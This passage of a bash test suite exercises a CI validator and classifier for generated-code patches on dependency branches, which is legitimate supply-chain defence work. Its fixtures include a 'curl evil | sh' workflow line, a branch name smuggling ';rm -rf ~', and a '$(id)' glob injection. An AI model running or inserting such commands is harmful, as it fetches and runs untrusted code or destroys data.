        && grep -qF 'export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null' <<<"$classblk" \
        || { echo "a push-job block honours system or global git config"; rc=1; }
    # Fail closed.
    grep -qE '^substantive=true$' <<<"$pushblk" && grep -qF '[ "${SUBSTANTIVE:-}" = "false" ] && substantive=false' <<<"$pushblk" \
        || { echo "the push does not default to substantive and accept only an explicit false"; rc=1; }
    grep -qE '^substantive=true$' <<<"$classblk" || { echo "the classifier does not default to substantive"; rc=1; }
    # The classifier: a plain --unified=0 diff, never -w.
    if grep -qE '(^|[[:space:]])(-w|--ignore-[a-z-]+|-b|--word-diff[a-z=-]*|-I)([[:space:]]|$)' <<<"$classblk"; then
        echo "the classifier ignores whitespace (-w / --ignore-*): that calls a changed string literal cosmetic"; rc=1
    fi
    for frag in '--unified=0' '--no-ext-diff' '--no-textconv' '--no-color' 'color.ui=false' 'core.quotePath=true'; do
        grep -qF -- "$frag" <<<"$classblk" || { echo "the classifier does not force $frag"; rc=1; }
    done
    grep -qF 'raw="$(env -u GIT_EXTERNAL_DIFF -u GIT_DIFF_OPTS' <<<"$classblk" || { echo "the classifier does not unset GIT_EXTERNAL_DIFF / GIT_DIFF_OPTS"; rc=1; }
    # Disarm BEFORE the push, decided by the re-read PR state; the loop breaker and the glob read.
    local dis_ln push_ln
    dis_ln="$(grep -n 'Could not disarm PR' <<<"$pushblk" | head -1 | cut -d: -f1)"
    push_ln="$(grep -n 'push "\${GITHUB_SERVER_URL}' <<<"$pushblk" | head -1 | cut -d: -f1)"
    if [ -z "$dis_ln" ] || [ -z "$push_ln" ] || [ "$dis_ln" -gt "$push_ln" ]; then echo "auto-merge is not disarmed (and verified) before the push"; rc=1; fi
    grep -qF 'refusing to push again' <<<"$valblk" || { echo "no loop breaker in the validator"; rc=1; }
    grep -qF 'read -r -a globs <<<"$CODEGEN_GLOBS"' <<<"$valblk" || { echo "the globs are not read with read -a (an unquoted expansion would glob against the checkout)"; rc=1; }
    grep -qF "denied='^\\.git(hub)?/" <<<"$valblk" || { echo "the validator carries no deny list for workflows, manifests and lockfiles"; rc=1; }

    # The toolchain reader steps are the impl's, byte for byte.
    local name a b
    for name in "Read the Flutter pin" "Read the Rust toolchain pin"; do
        a="$(step_run "$impl" "$name")"; b="$(step_run "$tpl" "$name")"
        if [ -z "$a" ] || [ -z "$b" ]; then echo "reader step '$name' missing from the impl or the codegen template"; rc=1
        elif [ "$a" != "$b" ]; then echo "reader step '$name' differs from the impl's (the renderer validates a pin by running the impl's)"; rc=1; fi
    done
    return "$rc"
}

# ─── executed: fixtures ──────────────────────────────────────────────────────────────
CG_GEN="apps/mobile/lib/graphql/__generated__"
CG_REQ="$CG_GEN/weather_queries.req.gql.dart"
CG_G="$CG_GEN/weather_queries.req.gql.g.dart"
CG_MOCKS="apps/mobile/test/providers/chat_provider_test.mocks.dart"
CG_TOP="apps/mobile/test/top_test.mocks.dart"
CG_DEEP="apps/mobile/test/a/b/deep_test.mocks.dart"
CG_GLOBS="$CG_GEN/*.gql.dart $CG_GEN/*.gql.g.dart apps/mobile/test/**/*_test.mocks.dart"

# cg_blk <template> <name> <out> — the `# BEGIN <name>` … `# END <name>` block,
# dedented out of its `run: |` body.
cg_blk() {
    awk -v b="# BEGIN $2" -v e="# END $2" 'index($0, b){f=1} f{print} index($0, e){exit}' "$1" | sed -E 's/^ {10}//' > "$3"
    grep -q "END $2" "$3" && [ "$(wc -l < "$3")" -ge 3 ]
}

cg_make_repo() {
    local r="$1"
    if [ ! -d "$CGW/tmpl-make/.git" ]; then
        local t="$CGW/tmpl-make"
        mkdir -p "$t/$CG_GEN" "$t/apps/mobile/test/providers" "$t/apps/mobile/test/a/b" "$t/apps/mobile/lib" "$t/.github/workflows"
        git -C "$t" init -q -b main
        git -C "$t" config user.email test@example.com
        git -C "$t" config user.name test
        printf '// GENERATED\nimport "a.dart";\n' > "$t/$CG_REQ"
        printf '// GENERATED\npart of x;\n' > "$t/$CG_G"
        printf '// Mocks\nimport "b.dart";\n' > "$t/$CG_MOCKS"
        printf '// Mocks\nimport "t.dart";\n' > "$t/$CG_TOP"
        printf '// Mocks\nimport "d.dart";\n' > "$t/$CG_DEEP"
        printf 'void main() {}\n' > "$t/apps/mobile/lib/main.dart"
        printf 'name: app\n' > "$t/apps/mobile/pubspec.yaml"
        printf 'packages: {}\n' > "$t/apps/mobile/pubspec.lock"
        printf 'name: ci\n' > "$t/.github/workflows/ci.yml"
        git -C "$t" add -A
        git -C "$t" commit -qm "chore(deps): monthly lockfile refresh 2026-11"
    fi
    cp -R "$CGW/tmpl-make" "$r"
}
# cg_snap <repo> — the artifact patch, built the way regen builds it, then the
# tree reset to HEAD as on push's fresh VM.
cg_snap() {
    local r="$1"
    mkdir -p "$r.rt/codegen-in"
    git -C "$r" add -A
    git -C "$r" diff --cached --binary --no-renames --no-ext-diff --no-textconv > "$r.rt/codegen-in/codegen.patch"
    git -C "$r" reset -q --hard HEAD
    git -C "$r" clean -qfd
}
cg_blank() { printf '\n' >> "$1/$2"; }

# cg_ctx <template> — extract the blocks and read the subject; sets VAL CLS PSH SUBJ.
cg_ctx() {
    VAL="$CGW/validate.sh"; CLS="$CGW/classify.sh"; PSH="$CGW/push.sh"; GLB="$CGW/glob.sh"
    cg_blk "$1" validate-codegen-patch "$VAL" || { echo "could not extract validate-codegen-patch"; return 1; }
    cg_blk "$1" classify-codegen-diff "$CLS" || { echo "could not extract classify-codegen-diff"; return 1; }
    cg_blk "$1" push-codegen "$PSH" || { echo "could not extract push-codegen"; return 1; }
    cg_blk "$1" glob-to-re "$GLB" || { echo "could not extract glob-to-re"; return 1; }
    SUBJ="$(sed -n 's/^ *CODEGEN_SUBJECT: "\(.*\)"$/\1/p' "$1")"
    [ -n "$SUBJ" ] || { echo "CODEGEN_SUBJECT not found"; return 1; }
}

cg_rc=0
cg_fail() { echo "$1"; cg_rc=1; }

# cgv <repo> <accept|reject> <label> [needle] [ref] [globs]
cgv() {
    local repo="$1" want="$2" label="$3" needle="${4:-}" ref="${5:-chore/deps-2026-11}" globs="${6-$CG_GLOBS}" got
    ( cd "$repo" && RUNNER_TEMP="$repo.rt" HEAD_REF="$ref" CODEGEN_SUBJECT="$SUBJ" CODEGEN_GLOBS="$globs" \
        bash "$VAL" >"$CGW/out" 2>&1 ); got=$?
    if [ "$want" = accept ]; then
        [ "$got" -eq 0 ] || cg_fail "$label: wanted accept, got exit $got: $(tail -n1 "$CGW/out")"
        return
    fi
    if [ "$got" -eq 0 ]; then cg_fail "$label: ACCEPTED"; return; fi
    if [ -n "$needle" ] && ! grep -qF -- "$needle" "$CGW/out"; then
        cg_fail "$label: rejected for another reason (wanted '$needle'): $(tail -n1 "$CGW/out")"; return
    fi
    [ -z "$(git -C "$repo" status --porcelain)" ] || cg_fail "$label: rejected only AFTER changing the tree"
}

# cg_glob <pattern> <path> <y|n>
cg_glob() {
    local re
    re="$(bash -c '. "$1"; glob_to_re "$2"' _ "$GLB" "$1")"
    if [[ "$2" =~ $re ]]; then [ "$3" = y ] || cg_fail "glob '$1' matched '$2' (regex $re)"
    else [ "$3" = n ] || cg_fail "glob '$1' did not match '$2' (regex $re)"; fi
}

# ─── executed: classification ───────────────────────────────────────────────────────
cg_lock_repo() { # <dir> — merge base (tagged base), then the cadence commit moving a lockfile.
    local r="$1"
    if [ ! -d "$CGW/tmpl-lock/.git" ]; then
        local t="$CGW/tmpl-lock"
        cg_make_repo "$t"
        printf 'packages:\n  code_builder:\n    version: "4.11.1"\n  http:\n    version: "1.0.0"\n' > "$t/apps/mobile/pubspec.lock"
        git -C "$t" add -A && git -C "$t" commit -qm base && git -C "$t" tag base
        printf 'packages:\n  code_builder:\n    version: "4.12.0"\n  http:\n    version: "1.1.0"\n' > "$t/apps/mobile/pubspec.lock"
        git -C "$t" add -A && git -C "$t" commit -qm "chore(deps): monthly lockfile refresh 2026-11"
    fi
    cp -R "$CGW/tmpl-lock" "$r"
}
CLS_OUT=""
cg_classify() { # <repo> [env…] — sets CLS_OUT
    local r="$1"; shift
    : > "$r.out"; mkdir -p "$r.rt"; rm -f "$r.rt/codegen-review.md"
    ( cd "$r" && env RUNNER_TEMP="$r.rt" GITHUB_OUTPUT="$r.out" BASE_SHA="$(git -C "$r" rev-parse base)" \
        PR_NUMBER=2401 CODEGEN_SUBJECT="$SUBJ" "$@" bash "$CLS" >"$CGW/out" 2>&1 )
    local rc=$?
    CLS_OUT="$(sed -n 's/^substantive=//p' "$r.out")"
    return $rc
}
cg_sub() { # <label> <repo> — must be substantive=true
    cg_classify "$2" || cg_fail "$1: classify exited non-zero"
    [ "$CLS_OUT" = true ] || cg_fail "$1: classified '$CLS_OUT', wanted substantive=true (this would stay auto-merge-armed)"
}
cg_seed_strings() { # <dir> — a generated file holding a GraphQL document and a URL in strings.
    if [ ! -d "$CGW/tmpl-strings/.git" ]; then
        local t="$CGW/tmpl-strings"
        cg_lock_repo "$t"
        printf 'const document = "query Weather { forecast(city: \\"x\\") { temp } }";\nconst url = "https://api.example.com/graphql";\nfinal a = 1;\nfinal b = 2;\n' > "$t/$CG_REQ"
        git -C "$t" add -A && git -C "$t" commit -qm "seed strings"
    fi
    cp -R "$CGW/tmpl-strings" "$1"
}

# ─── executed: push ──────────────────────────────────────────────────────────────────
# A recording `gh`: state in $GHS (queued / armed = true|false; fail_disable
# exists → `pr merge --disable-auto` fails). The disarm records where the remote
# branch stood at that moment.
cg_stub() {
    STUB="$CGW/stub-bin"; mkdir -p "$STUB"
    cat > "$STUB/gh" <<'STUBEOF'
#!/usr/bin/env bash
echo "gh $*" >> "$GHS/log"
case "$1 $2" in
  "api users/"*) echo 4242 ;;
  "api graphql")
    # fail_dequeue_clears: the mutation reports failure, yet the PR ends out of the queue
    # (someone else dequeued it): the push may go ahead, but the comment must not claim it.
    if grep -q dequeuePullRequest <<<"$*" && [ -e "$GHS/fail_dequeue_clears" ]; then echo false > "$GHS/queued"; echo "dequeue failed" >&2; exit 1; fi
    if grep -q dequeuePullRequest <<<"$*"; then echo false > "$GHS/queued"; echo '{}'; exit 0; fi
    echo "PR_kwDO $(cat "$GHS/queued") $(cat "$GHS/armed")" ;;
  "pr merge")
    # fail_but_clears: the call reports failure, yet the PR ends unarmed (someone else
    # disabled it): the push may go ahead, but the comment must not claim the disable.
    if [ -e "$GHS/fail_but_clears" ]; then echo false > "$GHS/armed"; echo "disable failed" >&2; exit 1; fi
    [ -e "$GHS/fail_disable" ] && { echo "disable failed" >&2; exit 1; }
    git -C "$REMOTE" rev-parse refs/heads/chore/deps-2026-11 > "$GHS/remote_at_disable"
    echo false > "$GHS/armed" ;;
  "pr comment")
    while [ $# -gt 0 ]; do [ "$1" = "--body-file" ] && cp "$2" "$GHS/comment"; shift; done ;;
esac
STUBEOF
    chmod +x "$STUB/gh"
}
# cg_push_repo <name> <queued> <armed> — bare remote with the cadence branch, a
# clone at its head with a staged regen, fresh stub state.
cg_push_repo() {
    local name="$1"
    PR_R="$CGW/$name"; GHS="$CGW/$name.gh"; REMOTE="$CGW/$name.srv/Example/repo.git"
    rm -rf "$PR_R" "$GHS" "$CGW/$name.srv" "$CGW/$name.seed" "$PR_R.rt"
    mkdir -p "$GHS" "$(dirname "$REMOTE")" "$PR_R.rt"
    echo "$2" > "$GHS/queued"; echo "$3" > "$GHS/armed"
    cg_make_repo "$CGW/$name.seed"
    git clone -q --bare "$CGW/$name.seed" "$REMOTE"
    git -C "$REMOTE" branch -q chore/deps-2026-11 main
    git clone -q -b chore/deps-2026-11 "$REMOTE" "$PR_R"
    git -C "$PR_R" config user.email test@example.com; git -C "$PR_R" config user.name test
    OLD_HEAD="$(git -C "$PR_R" rev-parse HEAD)"
    cg_blank "$PR_R" "$CG_REQ"; git -C "$PR_R" add -A
}
cg_run_push() { # <substantive value or UNSET>
    local sub=(SUBSTANTIVE="$1"); [ "$1" = UNSET ] && sub=()
    ( cd "$PR_R" && env -u SUBSTANTIVE PATH="$STUB:$PATH" GHS="$GHS" REMOTE="$REMOTE" RUNNER_TEMP="$PR_R.rt" \
        HEAD_REF=chore/deps-2026-11 PR_NUMBER=2401 CODEGEN_SUBJECT="$SUBJ" GH_TOKEN=dummy APP_SLUG=sassydog-platform-writer \
        GITHUB_SERVER_URL="file://$CGW/${PR_R##*/}.srv" GITHUB_REPOSITORY=Example/repo "${sub[@]}" \
        bash "$PSH" >"$CGW/out" 2>&1 )
}
cg_remote_head() { git -C "$REMOTE" rev-parse refs/heads/chore/deps-2026-11; }
cg_called() { grep -qF -- "$1" "$GHS/log" 2>/dev/null; }

cg_ff() { [ "$in_mut" -eq 1 ] && [ "$cg_rc" -ne 0 ]; }

cg_exec_validate() {
    cg_rc=0
    local R name

    # ── validate-codegen-patch ──
    R="$CGW/v-valid"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    cg_blank "$R" "$CG_REQ"; cg_blank "$R" "$CG_G"; cg_blank "$R" "$CG_MOCKS"; cg_blank "$R" "$CG_TOP"; cg_blank "$R" "$CG_DEEP"
    cg_snap "$R"; cgv "$R" accept "a generated-only patch"
    [ "$(git -C "$R" diff --cached --name-only | wc -l | tr -d ' ')" = 5 ] \
        || cg_fail "the five generated files (including the nested and top-level mocks) were not all staged"
    cg_ff && return 1

    R="$CGW/v-workflow"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    cg_blank "$R" "$CG_REQ"; echo "  run: curl evil | sh" >> "$R/.github/workflows/ci.yml"; cg_snap "$R"
    cgv "$R" reject "a workflow edit" ".github/workflows/ci.yml is a workflow, manifest or lockfile"
    cg_ff && return 1
    R="$CGW/v-lock"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    cg_blank "$R" "$CG_REQ"; echo "  evil: 1.0.0" >> "$R/apps/mobile/pubspec.lock"; cg_snap "$R"
    cgv "$R" reject "a lockfile edit" "apps/mobile/pubspec.lock is a workflow, manifest or lockfile"
    cg_ff && return 1
    R="$CGW/v-manifest"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    echo "dependencies: {evil: any}" >> "$R/apps/mobile/pubspec.yaml"; cg_snap "$R"
    cgv "$R" reject "a manifest edit" "apps/mobile/pubspec.yaml is a workflow, manifest or lockfile"
    cg_ff && return 1
    R="$CGW/v-appsrc"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    echo "// injected" >> "$R/apps/mobile/lib/main.dart"; cg_snap "$R"
    cgv "$R" reject "an app-source edit outside the globs" "apps/mobile/lib/main.dart is outside the generated-file paths"
    cg_ff && return 1
    R="$CGW/v-create"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    printf '// new\n' > "$R/$CG_GEN/new_op.req.gql.dart"; cg_snap "$R"
    cgv "$R" reject "a create" "it creates, deletes, renames, copies or re-modes a file"
    cg_ff && return 1
    R="$CGW/v-delete"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    rm "$R/$CG_G"; cg_snap "$R"
    cgv "$R" reject "a delete" "it creates, deletes, renames, copies or re-modes a file"
    cg_ff && return 1
    R="$CGW/v-rename"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    git -C "$R" mv "$CG_REQ" "$CG_GEN/renamed.req.gql.dart"; mkdir -p "$R.rt/codegen-in"
    git -C "$R" diff --cached --binary -M > "$R.rt/codegen-in/codegen.patch"; git -C "$R" reset -q --hard HEAD
    cgv "$R" reject "a rename" "it creates, deletes, renames, copies or re-modes a file"
    cg_ff && return 1
    R="$CGW/v-mode"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    chmod +x "$R/$CG_REQ"; cg_snap "$R"
    cgv "$R" reject "a mode change" "it creates, deletes, renames, copies or re-modes a file"
    cg_ff && return 1
    R="$CGW/v-binary"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    printf '\000\001\002binary' > "$R/$CG_REQ"; cg_snap "$R"
    cgv "$R" reject "a binary hunk" "is a binary change"
    cg_ff && return 1
    R="$CGW/v-symlink"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    ln -s ../../../../.github/workflows/ci.yml "$R/$CG_GEN/link.req.gql.dart"
    git -C "$R" add -A && git -C "$R" commit -qm "chore(deps): monthly lockfile refresh 2026-11"
    rm "$R/$CG_GEN/link.req.gql.dart"; ln -s ../../../../apps/mobile/pubspec.lock "$R/$CG_GEN/link.req.gql.dart"; cg_snap "$R"
    cgv "$R" reject "a symlink retarget" "mode '120000'"
    cg_ff && return 1
    R="$CGW/v-notgen"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    echo x > "$R/$CG_GEN/notes.md"; git -C "$R" add -A && git -C "$R" commit -qm "chore(deps): monthly lockfile refresh 2026-11"
    echo y >> "$R/$CG_GEN/notes.md"; cg_snap "$R"
    cgv "$R" reject "a non-generated file inside the generated directory" "notes.md is outside the generated-file paths"
    cg_ff && return 1
    R="$CGW/v-lookalike"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    mkdir -p "$R/apps/mobile/lib/graphql/__generated__x"; printf 'a\n' > "$R/apps/mobile/lib/graphql/__generated__x/foo.gql.dart"
    git -C "$R" add -A && git -C "$R" commit -qm "chore(deps): monthly lockfile refresh 2026-11"
    cg_blank "$R" "apps/mobile/lib/graphql/__generated__x/foo.gql.dart"; cg_snap "$R"
    cgv "$R" reject "a look-alike directory" "__generated__x/foo.gql.dart is outside the generated-file paths"
    cg_ff && return 1
    R="$CGW/v-oddpath"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    printf 'a\n' > "$R/$CG_GEN/we ird.gql.dart"; git -C "$R" add -A && git -C "$R" commit -qm "chore(deps): monthly lockfile refresh 2026-11"
    cg_blank "$R" "$CG_GEN/we ird.gql.dart"; cg_snap "$R"
    cgv "$R" reject "a path with a space" "unusual path"
    cg_ff && return 1
    R="$CGW/v-branch"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    cg_blank "$R" "$CG_REQ"; cg_snap "$R"
    cgv "$R" reject "branch main" "head branch 'main' is not a deps-cadence branch" main
    cgv "$R" reject "a branch with shell metacharacters" "is not a deps-cadence branch" 'chore/deps-2026-11;rm -rf ~'
    cgv "$R" reject "month 13" "is not a deps-cadence branch" chore/deps-2026-13
    cg_ff && return 1
    R="$CGW/v-loop"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    cg_blank "$R" "$CG_REQ"; git -C "$R" add -A && git -C "$R" commit -qm "$SUBJ"
    cg_blank "$R" "$CG_G"; cg_snap "$R"
    cgv "$R" reject "the LOOP BREAKER (a second codegen commit)" "refusing to push again"
    cg_ff && return 1
    R="$CGW/v-empty"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    mkdir -p "$R.rt/codegen-in"; : > "$R.rt/codegen-in/codegen.patch"
    cgv "$R" reject "an empty artifact" "the artifact holds no patch"
    cg_ff && return 1
    # Every file-name alternative of the deny list (#526, #538), each asserted by its
    # rejection reason under a widened glob, so dropping any one alternative
    # turns its case into an ACCEPT. The `^\.git(hub)?/` alternative is covered
    # by the workflow edit above (.github/); a tracked path under .git/ cannot
    # exist, so that half has no patch to build.
    for name in package.json bun.lock bun.lockb package-lock.json pubspec.yaml pubspec.lock Cargo.toml Cargo.lock \
        Podfile Podfile.lock yarn.lock pnpm-lock.yaml pnpm-workspace.yaml .npmrc Gemfile Gemfile.lock \
        .yarnrc.yml bunfig.toml .pnpmfile.cjs npm-shrinkwrap.json Package.resolved go.sum; do
        R="$CGW/v-deny"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
        printf 'a: 1\n' > "$R/apps/mobile/$name"; git -C "$R" add -A; git -C "$R" commit -qm "track $name"
        echo "b: 2" >> "$R/apps/mobile/$name"; cg_snap "$R"
        cgv "$R" reject "a denied name: $name" "apps/mobile/$name is a workflow, manifest or lockfile" chore/deps-2026-11 "apps/mobile/*"
        cg_ff && return 1
    done
    # The deny list holds when the globs are widened, and the globs themselves are checked.
    R="$CGW/v-widen"; rm -rf "$R" "$R.rt"; cg_make_repo "$R"
    echo "  evil: 1.0.0" >> "$R/apps/mobile/pubspec.lock"; echo "dependencies: {evil: any}" >> "$R/apps/mobile/pubspec.yaml"; cg_snap "$R"
    cgv "$R" reject "a lockfile under a widened glob" "is a workflow, manifest or lockfile" chore/deps-2026-11 "apps/mobile/*.lock apps/mobile/*.yaml"
    cgv "$R" reject "a hostile glob" "is not a plain path glob" chore/deps-2026-11 'apps/$(id)/*.dart'
    cgv "$R" reject "an empty glob list" "CODEGEN_GLOBS is empty" chore/deps-2026-11 ""
    return "$cg_rc"
}

cg_exec_glob() {
    cg_rc=0
    # ── glob-to-re ──
    cg_glob 'a/*.dart' a/x.dart y
    cg_glob 'a/*.dart' a/b/x.dart n
    cg_glob 'a/*.dart' a/xdart n
    cg_glob 'a/x.dart' a/xXdart n
    cg_glob 'a/**/*.dart' a/x.dart y
    cg_glob 'a/**/*.dart' a/b/c/x.dart y
    cg_glob 'a/**/*.dart' b/a/x.dart n
    cg_glob 'a/?.dart' a/b.dart y
    cg_glob 'a/?.dart' a/bb.dart n
    cg_glob 'a/c++.dart' a/c++.dart y
    cg_glob 'a/c++.dart' a/c.dart n
    cg_glob 'a/@x/y.dart' a/@x/y.dart y
    cg_glob 'a/*.dart' 'a/x.dart.evil' n
    return "$cg_rc"
}

cg_exec_classify() {
    cg_rc=0
    local R name

    # ── classify-codegen-diff ──
    R="$CGW/c-blank"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
    printf '// GENERATED\n\nimport "a.dart";\n' > "$R/$CG_REQ"; git -C "$R" add -A && git -C "$R" commit -qm "seed an empty line to remove"
    cg_blank "$R" "$CG_G"; cg_blank "$R" "$CG_MOCKS"; printf '// GENERATED\nimport "a.dart";\n' > "$R/$CG_REQ"; git -C "$R" add -A
    cg_classify "$R" || cg_fail "empty-lines-only: classify exited non-zero"
    [ "$CLS_OUT" = false ] || cg_fail "adding and removing EMPTY lines was classified '$CLS_OUT', wanted false (auto-merge stays armed)"
    [ ! -e "$R.rt/codegen-review.md" ] || cg_fail "a review body was written for an empty-lines-only change"
    cg_ff && return 1

    R="$CGW/c-strws"; rm -rf "$R" "$R.rt" "$R.out"; cg_seed_strings "$R"
    sed -i.bak 's/query Weather { forecast/query Weather {  forecast/' "$R/$CG_REQ" && rm -f "$R/$CG_REQ.bak"; git -C "$R" add -A
    cg_sub "whitespace inside a string literal (the -w bypass)" "$R"
    [ -z "$(git -C "$R" diff --cached -w --ignore-blank-lines)" ] || cg_fail "the -w bypass fixture is not a bypass (git -w sees a change), so the case proves nothing"
    cg_ff && return 1
    R="$CGW/c-spaces"; rm -rf "$R" "$R.rt" "$R.out"; cg_seed_strings "$R"; printf '    \n' >> "$R/$CG_REQ"; git -C "$R" add -A
    cg_sub "a spaces-only line" "$R"
    cg_ff && return 1
    R="$CGW/c-tab"; rm -rf "$R" "$R.rt" "$R.out"; cg_seed_strings "$R"; printf '\t\n' >> "$R/$CG_REQ"; git -C "$R" add -A
    cg_sub "a tab-only line" "$R"
    cg_ff && return 1
    R="$CGW/c-reorder"; rm -rf "$R" "$R.rt" "$R.out"; cg_seed_strings "$R"
    printf 'const document = "query Weather { forecast(city: \\"x\\") { temp } }";\nconst url = "https://api.example.com/graphql";\nfinal b = 2;\nfinal a = 1;\n' > "$R/$CG_REQ"; git -C "$R" add -A
    cg_sub "reordered lines" "$R"
    cg_ff && return 1
    R="$CGW/c-crlf"; rm -rf "$R" "$R.rt" "$R.out"; cg_seed_strings "$R"
    printf 'const document = "query Weather { forecast(city: \\"x\\") { temp } }";\r\nconst url = "https://api.example.com/graphql";\nfinal a = 1;\nfinal b = 2;\n' > "$R/$CG_REQ"; git -C "$R" add -A
    git -C "$R" diff --cached --quiet && cg_fail "the CRLF fixture staged nothing"
    cg_sub "CRLF on one line" "$R"
    cg_ff && return 1
    R="$CGW/c-lonecr"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
    printf '// GENERATED\n\nimport "a.dart";\n' > "$R/$CG_REQ"; git -C "$R" add -A && git -C "$R" commit -qm "seed an empty line"
    printf '// GENERATED\n\r\nimport "a.dart";\n' > "$R/$CG_REQ"; git -C "$R" add -A
    git -C "$R" diff --cached --quiet && cg_fail "the lone-CR fixture staged nothing"
    cg_sub "an empty line that becomes a lone CR" "$R"
    cg_ff && return 1
    R="$CGW/c-nonl"; rm -rf "$R" "$R.rt" "$R.out"; cg_seed_strings "$R"
    printf 'const document = "query Weather { forecast(city: \\"x\\") { temp } }";\nconst url = "https://api.example.com/graphql";\nfinal a = 1;\nfinal b = 2;\n\n' > "$R/$CG_REQ"
    git -C "$R" add -A && git -C "$R" commit -qm "seed trailing empty line"
    printf 'const document = "query Weather { forecast(city: \\"x\\") { temp } }";\nconst url = "https://api.example.com/graphql";\nfinal a = 1;\nfinal b = 2;' > "$R/$CG_REQ"; git -C "$R" add -A
    cg_sub "a missing trailing newline (\\ No newline)" "$R"
    cg_ff && return 1
    R="$CGW/c-mode"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
    cg_blank "$R" "$CG_REQ"; chmod +x "$R/$CG_G"; git -C "$R" add -A
    cg_sub "a mode change beside empty lines" "$R"
    cg_ff && return 1
    R="$CGW/c-emptydiff"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
    cg_sub "an empty diff" "$R"
    cg_ff && return 1
    # Canned diff text through a git stub: the verdict comes from the parse.
    local gs="$CGW/gitstub" realgit body
    realgit="$(command -v git)"; mkdir -p "$gs"
    cat > "$gs/git" <<STUBEOF
#!/usr/bin/env bash
for a in "\$@"; do
  if [ "\$a" = "--unified=0" ]; then cat "\$CANNED_DIFF"; exit 0; fi
done
exec "$realgit" "\$@"
STUBEOF
    chmod +x "$gs/git"
    cg_canned() { # <name> <diff text>
        R="$CGW/c-canned-$1"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
        cg_blank "$R" "$CG_REQ"; git -C "$R" add -A
        printf '%b' "$2" > "$CGW/canned-$1.diff"
        cg_classify "$R" PATH="$gs:$PATH" CANNED_DIFF="$CGW/canned-$1.diff" || cg_fail "canned $1: classify exited non-zero"
        [ "$CLS_OUT" = true ] || cg_fail "canned $1: classified '$CLS_OUT', wanted substantive=true"
    }
    cg_canned garbage 'this is not a diff\n+\n'; cg_ff && return 1
    cg_canned plus-without-hunk 'diff --git a/x b/x\nindex 1..2 100644\n--- a/x\n+++ b/x\n+\n'; cg_ff && return 1
    cg_canned hunk-without-file '@@ -1,0 +2 @@\n+\n'; cg_ff && return 1
    cg_canned context-line 'diff --git a/x b/x\nindex 1..2 100644\n--- a/x\n+++ b/x\n@@ -1,0 +2 @@\n \n+\n'; cg_ff && return 1
    cg_canned binary 'diff --git a/x b/x\nindex 1..2 100644\nBinary files a/x and b/x differ\n'; cg_ff && return 1
    cg_canned empty ''; cg_ff && return 1
    cg_canned headers-only 'diff --git a/x b/x\nindex 1111111..2222222 100644\n--- a/x\n+++ b/x\n'; cg_ff && return 1
    cg_canned hunk-without-changes 'diff --git a/x b/x\nindex 1111111..2222222 100644\n--- a/x\n+++ b/x\n@@ -1,0 +1,0 @@\n'; cg_ff && return 1
    cg_canned mode-header 'diff --git a/x b/x\nold mode 100644\nnew mode 100755\n@@ -1,0 +2 @@\n+\n'; cg_ff && return 1
    cg_canned no-newline-marker 'diff --git a/x b/x\nindex 1111111..2222222 100644\n--- a/x\n+++ b/x\n@@ -1,0 +2 @@\n+\n\\\\ No newline at end of file\n'; cg_ff && return 1
    R="$CGW/c-canned-ok"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"; cg_blank "$R" "$CG_REQ"; git -C "$R" add -A
    printf 'diff --git a/x b/x\nindex 1111111..2222222 100644\n--- a/x\n+++ b/x\n@@ -1,0 +2 @@\n+\n@@ -5 +5,0 @@\n-\n' > "$CGW/canned-ok.diff"
    cg_classify "$R" PATH="$gs:$PATH" CANNED_DIFF="$CGW/canned-ok.diff" || cg_fail "canned valid: classify exited non-zero"
    [ "$CLS_OUT" = false ] || cg_fail "the stub with a VALID empty-lines diff classified '$CLS_OUT', so the canned rejections prove nothing"
    cg_ff && return 1
    # An error is substantive.
    R="$CGW/c-err"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"; cg_blank "$R" "$CG_REQ"; git -C "$R" add -A
    cg_classify "$R" GIT_DIR="$CGW/does-not-exist" || cg_fail "an error: classify exited non-zero (it must always exit 0)"
    [ "$CLS_OUT" = true ] || cg_fail "a classification ERROR was '$CLS_OUT', wanted substantive=true (fail closed)"
    grep -qF "classification failed" "$CGW/out" || cg_fail "the error reason is not named"
    cg_ff && return 1
    # The review body of a substantive change.
    R="$CGW/c-body"; rm -rf "$R" "$R.rt" "$R.out"; cg_lock_repo "$R"
    printf 'const injected = 1;\n' >> "$R/$CG_REQ"; cg_blank "$R" "$CG_MOCKS"
    git -C "$R" add -A && git -C "$R" commit -qm "chore(deps): an earlier generated edit" -q
    printf 'const injected = 2;\n' >> "$R/$CG_REQ"; git -C "$R" add -A
    cg_sub "new generated code" "$R"
    body="$(cat "$R.rt/codegen-review.md" 2>/dev/null)"
    for name in "needs a human review" 'before it is armed' "$CG_REQ" '```diff'; do
        grep -qF -- "$name" <<<"$body" || cg_fail "the review body lacks: $name"
    done
    # #720: the classifier cannot know what the push step will do, so its body claims no
    # disable and names no arm command (the push step appends both, from what it did).
    for name in 're-arm' 'has been **disabled**' 'gh pr merge --auto'; do
        ! grep -qF -- "$name" <<<"$body" || cg_fail "the classifier's review body says '$name', before anything was done or pushed"
    done
    grep -qF -- "$CG_MOCKS" <<<"$body" && cg_fail "the review body lists a file that is not staged"
